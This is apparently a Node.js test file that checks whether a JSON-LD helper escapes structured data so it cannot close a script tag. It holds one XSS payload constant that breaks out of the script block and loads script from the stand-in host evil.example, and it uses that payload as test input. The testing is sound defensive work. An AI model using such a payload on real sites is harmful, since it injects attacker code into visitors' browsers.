import test from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync, readdirSync, statSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import { jsonLdText } from '../json-ld.ts'

const root = fileURLToPath(new URL('../../../', import.meta.url))

function files(dir, out = []) {
  for (const name of readdirSync(root + dir)) {
    const path = `${dir}/${name}`
    if (statSync(root + path).isDirectory()) files(path, out)
    else if (/\.(ts|tsx)$/.test(name)) out.push(path)
  }
  return out
}

const ATTACK = '</script><script src=//evil.example/x.js></script>'

test('a shop name and a product name with </script> cannot close the structured data block', () => {
  const data = {
    '@type': 'Product', name: `Lamp ${ATTACK}`,
    offers: { seller: { '@type': 'Organization', name: ATTACK } },
    review: [{ reviewBody: '<!-- <script> & more' }],
  }
  const text = jsonLdText(data)
  assert.equal(text.includes('<'), false, 'a < reached the page')
  assert.equal(text.includes('>'), false, 'a > reached the page')
  assert.equal(text.includes('&'), false, 'an & reached the page')
  assert.equal(/<\/script/i.test(text), false)
  // Still the same data to anything that reads it as JSON.
  assert.deepEqual(JSON.parse(text), data)
})

test('the line separators JSON allows and old script parsers do not are escaped', () => {
  const data = { name: 'a\u2028b\u2029c' }
  const text = jsonLdText(data)
  assert.equal(text.includes('\u2028'), false)
  assert.equal(text.includes('\u2029'), false)
  assert.deepEqual(JSON.parse(text), data)
})

test('ordinary data is written as plain JSON', () => {
  assert.equal(jsonLdText({ name: 'Desk lamp', price: 1500 }), '{"name":"Desk lamp","price":1500}')
})

test('no page writes JSON into a script tag without the helper', () => {
  for (const file of files('src')) {
    const text = readFileSync(root + file, 'utf8')
    assert.doesNotMatch(text, /__html:\s*JSON\.stringify\(/, file)
  }
})
